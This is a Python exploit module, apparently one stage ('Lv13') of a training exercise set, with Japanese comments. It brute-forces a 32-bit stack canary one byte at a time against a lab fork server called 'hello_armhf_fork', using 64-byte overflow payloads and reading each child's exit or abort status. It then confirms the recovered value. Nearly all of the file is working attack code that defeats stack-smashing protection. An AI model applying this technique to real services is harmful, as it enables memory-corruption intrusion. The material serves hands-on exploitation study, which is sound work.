"""fork サーバの canary を1バイトずつ総当たりする（Lv13）。

題材 `hello_armhf_fork` は「長さ2バイト（リトルエンディアン）＋本体」を受け取り、
**fork した子**で `char buf[64]` に memcpy する（溢れる）。canary は fork で子に
コピーされるので、子ごとに同じ値。だから

  - 間違ったバイトを送る → 子が SIGABRT（`child signal 6`）
  - 当たったバイトを送る → 子が正常終了（`child exit 0`）

という判定だけで1バイトずつ確定できる。32bit の canary は4バイトで LSB は 0x00 と
分かっているので、**3バイト × 平均128回**で済む（aarch64 は 7 バイト）。

この段階は確率ではなく総当たりなので、必ず当たる（時間だけがコスト）。
"""
from .common import *

from . import marker as stage_marker

MARKER = stage_marker(13).encode()
BUF = 64

# 1 回の送信で 1 回 fork する題材なので、送信回数がそのまま fork 数になる。上限を
# 置かないと、サーバ側が子を reap しないビルドに変わったときに pid を使い切り、
# 「canary を確定できなかった」という原因と無関係な失敗になる（x64 は MAX_FORKS=4000）。
MAX_FORKS = 4000


def _recv_verdict(io) -> bytes | None:
    """fork サーバから 1 行の判定（`child signal` / `child exit`）を読む。EOF/タイムアウトは None。"""
    while True:
        try:
            line = io.recvline(timeout=15)
        except EOFError:
            return None
        if not line:
            return None
        if line.startswith((b"child signal", b"child exit")):
            return line.strip()


def run() -> bool:
    io = spawn("hello_armhf_fork")
    forks = 0

    def send(payload: bytes):
        """判定行を返す。時間切れ・切断は None（「外れ」と混ぜない）。"""
        nonlocal forks
        forks += 1
        if forks > MAX_FORKS:
            log.failure(f"fork が {MAX_FORKS} 回を超えた（サーバが子を reap していない？）")
            return None
        io.send(len(payload).to_bytes(2, "little") + payload)
        return _recv_verdict(io)

    known = b"\x00"                      # canary の LSB は 0x00
    tries = []
    for pos in range(3):
        hit = None
        for guess in range(256):
            ans = send(b"A" * BUF + known + bytes([guess]))
            if ans is None:
                log.failure("fork サーバが応答しない（時間切れ／切断）")
                io.close()
                return False
            if ans == b"child exit 0":
                hit = guess
                tries.append(guess + 1)
                break
        if hit is None:
            log.failure(f"{pos + 1} バイト目が確定できない")
            io.close()
            return False
        known += bytes([hit])
        log.info(f"{pos + 1} バイト目 = {hit:#04x}（{tries[-1]} 回目で当たり）")

    log.info(f"canary = {known.hex()} / 合計 {sum(tries)} 回の試行")

    # 回収した canary で通す / わざと外して落とす、の両方を確かめる
    ok = send(b"A" * BUF + known) == b"child exit 0"
    bad = send(b"A" * BUF + b"\x00" + b"\xff" * 3) == b"child signal 6"
    io.close()
    log.info(f"回収した値で通す={ok} / 誤った値で落ちる={bad}")
    if not (ok and bad):
        log.failure("総当たりの前後関係がおかしい")
        return False
    print(MARKER.decode())
    return True
